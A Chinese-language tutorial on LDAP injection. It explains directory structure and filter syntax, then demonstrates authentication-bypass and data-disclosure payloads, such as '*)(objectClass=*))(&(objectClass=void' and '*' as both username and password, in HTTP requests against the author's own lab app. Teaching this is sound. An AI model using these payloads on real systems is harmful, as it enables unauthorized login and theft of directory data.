# **LDAP注入**

## **· 什么是LDAP**

> **轻型目录访问协议**（Lightweight Directory Access Protocol，缩写：LDAP）。LDAP是一种**通讯协议**，LDAP支持TCP/IP。可以说LDAP类似于mysql数据库，用来存储目录。

LDAP就是一个类似于“目录服务”的特殊数据库，用来保存描述性的、基于属性的详细信息，支持过滤功能。它是动态的，灵活的，易扩展的。

类似于：人员组织管理，电话簿，地址簿…等等。ldap 可能内网会多点，但也有很多开了外网的查询接口。

`默认的端口是 389`，`加密的端口是 636`，信息搜集的时候也可以关注下。

> LDAP目录树形结构，存储在叶子节点上

![1761566440234](images/1761566440234.png)

![1761566572851](images/1761566572851.png)

> `dn`标志一条记录，描述一条数据的详细路径（根）
>
> `dc`表示一条记录所属区域，相当于数据库（表示一棵树）
>
> `ou`表示一条记录所属组织（表示树的分支）
>
> `cn`表示一条记录的名字，相当于数据库中的主键即需要查找的目标

### 1.根节点（Base dc）

```bash
dc=mydomain, dc=org
```

- **dc** = Domain Component（域组件）
- 这是 LDAP 目录的根，相当于 `mydomain.org` 这个域名
- 所有其他条目都位于这个根之下

### 2.组织单元（ou）

> 从根节点下分出多个` ou`（Organizational Unit - 组织单元）：

```bash
ou=admin
ou=people  
ou=device
ou=marketing
ou=network
```

`这些 ou 用于对目录中的对象进行分类管理：`

- **admin** - 管理员相关条目
- **people** - 人员/用户条目
- **device** - 设备相关条目
- **marketing** - 市场部门条目
- **network** - 网络相关条目



###  3.具体条目（Entries）

在相应的 ou 下包含具体的 **cn**（Common Name - 通用名称）条目：

#### 在 `ou=admin` 下：

```bash
cn=admin
```

- 这很可能是一个管理员账户

#### 在 `ou=device` 下：

```bash
cn=admin
```

- 这可能是一个设备名为"admin"的条目，或者是设备管理员账户

#### 在 `ou=network` 下：

```bash
cn=scott
cn=baby  
```

`两个网络相关的条目，可能是：`

- 网络设备名称
- 网络用户账户
- 网络服务账户



### 4.完整的可分辨名称(DN)

> 基于这个结构，完整 DN 可能是：

- `cn=admin, ou=admin, dc=mydomain, dc=org`
- `cn=scott, ou=network, dc=mydomain, dc=org`
- `cn=baby, ou=network, dc=mydomain, dc=org`

> LDAP 主要部署在：
>
> - **核心位置**：作为企业身份认证的基础设施
> - **跨平台场景**：连接操作系统、网络设备、Web 应用
> - **关键路径**：处于用户访问各种资源的认证通道上
>
> 正是由于这种核心地位，LDAP 的安全至关重要，一旦出现注入漏洞，影响范围会非常广泛。

---

##  **· LDAP语法**

### 逻辑操作符

| 操作符 | 描述                       | 语法                             |
| :----- | :------------------------- | :------------------------------- |
| `&`    | **与**：所有条件都必须为真 | `(&(condition1)(condition2)...)` |
| `|`    | **或**：至少一个条件为真   | `(|(condition1)(condition2)...)` |
| `!`    | **非**：条件为假           | `(!(condition))`                 |

### 属性比较操作符

| 操作符 | 描述                                                | 语法示例                        |
| :----- | :-------------------------------------------------- | :------------------------------ |
| `=`    | **等于**                                            | `(cn=John Doe)`                 |
| `~=`   | **约等于**（模糊匹配）                              | `(cn~=John)`                    |
| `>=`   | **大于或等于**                                      | `(uidNumber>=1000)`             |
| `<=`   | **小于或等于**                                      | `(uidNumber<=5000)`             |
| `=*`   | **存在**（判断属性是否存在，不关心值）              | `(department=*)`                |
| `:*=`  | **扩展匹配**（用于自定义规则，如 `caseExactMatch`） | `(cn:caseExactMatch:=John Doe)` |

---

## **· LDAP 注入的两种主要类型**

### A. 认证绕过

> 这是最常见、最危险的 LDAP 注入场景。

**攻击场景：** 登录页面。
**攻击目标：** 在不知道密码的情况下，以某个用户（甚至是任意用户）的身份登录。

**攻击过程：**

假设攻击者在 `username` 字段输入：`john)(uid=*))(&(uid=john`，而 `password` 字段可以留空或随意填写。

经过拼接后，最终的 LDAP 查询过滤器变成了：

```ldap
(&(objectClass=user)(uid=john)(uid=*))(&(uid=john)(password=whatever))
```

让我们来分解这个复杂的过滤器：

1. `(&(objectClass=user)(uid=john)(uid=*))` - 这是一个完整的查询。
   - `&` 表示 **AND** 操作。
   - 这个查询条件是：`objectClass=user` **AND** `uid=john` **AND** `uid=*`。
   - `uid=*` 是一个**通配符**，匹配 *任何* 存在 `uid` 属性的条目。
   - 只要存在一个 `objectClass=user` 且 `uid` 为 `john` 的条目，这个 `&` 查询就会返回 `true`。
2. `(&(uid=john)(password=whatever))` - 这是剩余的部分，但它被第一个闭合的括号 `))` 结束了，在大多数 LDAP 实现中，后续内容会被忽略或视为语法错误，但第一个查询已经执行成功了。

**结果：** 应用程序收到了一个匹配的条目（用户 `john`），于是认为凭据正确，允许攻击者以 `john` 的身份登录。

一个更简单、更经典的Payload是：

- **Username:** `*`
- **Password:** `*`
  生成的查询：

```ldap
(&(objectClass=user)(uid=*)(password=*))
```

这个查询会匹配目录中**第一个**同时拥有 `uid` 和 `password` 属性的用户对象，从而实现绕过。

### B. 信息泄露与未授权访问

这种攻击发生在搜索功能中，例如公司通讯录搜索。

**攻击场景：** 一个搜索用户的页面，可以根据姓名、部门等进行搜索。
**攻击目标：** 通过修改搜索条件，获取所有用户列表或其他部门的敏感信息。

假设正常的搜索“John”会生成：

```ldap
(&(objectClass=person)(cn=John))
```

攻击者在搜索框输入：`*)(objectClass=*))(&(objectClass=void`
拼接后的查询变为：

```ldap
(&(objectClass=person)(cn=*)(objectClass=*))(&(objectClass=void))
```

分解：

1. `(&(objectClass=person)(cn=*)(objectClass=*))`
   - 这个查询条件是：`objectClass=person` **AND** `cn=*` (匹配任何姓名) **AND** `objectClass=*` (匹配任何对象类)。
   - 这实际上会匹配目录中**所有** `objectClass` 包含 `person` 的条目。

**结果：** 攻击者看到了整个用户列表，而不是只包含“John”的结果。

---

## **· 漏洞复现**

> 自己搭建了一个具有LDAP服务的web应用

![1762086827325](images/1762086827325.png)

###  (1)正常功能测试

> 确认应用正常工作，为后续注入测试建立基线。

```http
GET /ldap-injection-demo/working_search.php?name=alice HTTP/1.1
Host: 10.0.0.222
```

![1762086993666](images/1762086993666.png)

只显示 Alice 的用户信息 , s执行的查询：`(cn=alice)`

### (2)基础注入测试

> `*` 是 LDAP 通配符，匹配任何值
>
> 查询 `(cn=*)` 返回所有具有 `cn` 属性的条目
>
> **危害**: 信息泄露，获取所有用户列表

```http
GET /ldap-injection-demo/working_search.php?name=* HTTP/1.1
Host: 10.0.0.222
```

![1762087131399](images/1762087131399.png)

显示所有用户 (alice, bob, charlie, admin) , 执行的查询：`(cn=*)`

### (3)复杂注入

> `)(` 闭合了原始条件并开始新条件
>
> `(objectClass=*)` 匹配任何对象类型
>
> 后面的 `(&(objectClass=void)` 被忽略或导致语法错误，但不影响前面查询执行
>
> **危害**: 绕过访问控制，获取所有目录条目

```http
GET /ldap-injection-demo/working_search.php?name=*)(objectClass=*))(&(objectClass=void HTTP/1.1
Host: 10.0.0.222
#Payload -> *)(objectClass=*))(&(objectClass=void
```

> 生成的查询:

```bash
(cn=*)(objectClass=*))(&(objectClass=void)
```

> 实际执行的部分:

```bash
(cn=*)(objectClass=*)
```

### (4)属性过滤注入

> 请求:

```http
GET /ldap-injection-demo/working_search.php?name=*)(description=Engineering HTTP/1.1
Host: 10.0.0.222
#Payload -> *)(description=Engineering 
```

**生成的查询:**

```ldap
(cn=*)(description=Engineering)
```

**实际效果:**

```ldap
(&(cn=*)(description=Engineering))
```

> **原理分析:**
>
> - 注入额外的过滤条件
> - 只返回 Engineering 部门的用户
> - **危害**: 精确信息提取，定向数据窃取

### (5)邮箱信息提取

> 请求:

```http
GET /ldap-injection-demo/working_search.php?name=*)(mail=* HTTP/1.1
Host: 10.0.0.222
#Payload -> *)(mail=*
```

> 生成的查询:

```ldap
(cn=*)(mail=*)
```

> 实际效果:

```ldap
(&(cn=*)(mail=*))
```

> **原理分析:**
>
> - 提取所有有邮箱属性的用户
> - **危害**: 获取敏感联系信息

### (6)逻辑 OR 注入

**请求:**

```http
GET /ldap-injection-demo/working_search.php?name=admin)(|(cn=admin HTTP/1.1
Host: 10.0.0.222
#Payload -> admin)(|(cn=admin
```

**生成的查询:**

```ldap
(cn=admin)(|(cn=admin)
```

> **原理分析:**
>
> - 使用 OR 操作符 `|` 构造复杂逻辑
> - 虽然语法不完整，但通常 LDAP 服务器会处理前面的有效部分
> - **危害**: 逻辑绕过尝试

### (7)越权案例

> 现假设下面的查询会向用户列举出所有可见的低安全等级文档：

```ldap
(&(directory=document)(security_level=low))
```

> 这里第一个参数”document”是用户入口，low是第二个参数的值。如果攻击者想列举出所有可见的高安全等级的文档，他可以利用如下的注入：

```ldap
document)(security_level=*))(&(directory=documents
```

> 生成的过滤器为：

```bash
#LDAP服务器仅会处理第一个过滤器而忽略第二个，因而只有下面的查询会被处理：
(&(directory=documents)(security_level=*))
而(&(direcroty=documents)(security_level=low))则会被忽略。
结果就是，所有安全等级的可用文档都会列举给攻击者，尽管他没有权限看它们。
```

---

## **· 技术特征对比表**

| 特征         | SQL 数据库                   | LDAP 目录                    |
| :----------- | :--------------------------- | :--------------------------- |
| **错误信息** | 包含表名、列名、SQL语法      | 包含 DN、对象类、属性名      |
| **特殊字符** | `'`, `"`, `;`, `--`, `#`     | `(`, `)`, `*`, `\`, `&`, `|` |
| **注入模式** | 联合查询、布尔盲注、时间盲注 | 过滤器注入、DN 注入          |
| **成功响应** | 数据库记录匹配               | 目录条目存在且密码正确       |
| **架构信息** | 数据库版本、表结构           | 目录树结构、对象类           |
| **通配符**   | `%` (LIKE 操作)              | `*` (LDAP 过滤器)            |

---

## · LDAP注入的灵魂

![1762259847892](images/1762259847892.png)

`原始查询`：

```bash
(&(objectClass=inetOrgPerson)(cn=alice))

payload -> '*)(objectClass=*)) (&(objectClass=void))'
```

`注入后`：

```bash
(&(objectClass=inetOrgPerson)(cn=`*)(objectClass=*)) (&(objectClass=void))`
```

**LDAP 执行**：

- 解析器遇到第一个完整的过滤器：`(&(objectClass=inetOrgPerson)(cn=*)(objectClass=*))`
- 执行这个过滤器，返回所有用户
- 遇到第二个过滤器：`(&(objectClass=void))`，可能：
  - 直接忽略（语法错误）
  - 报错但不影响前面结果

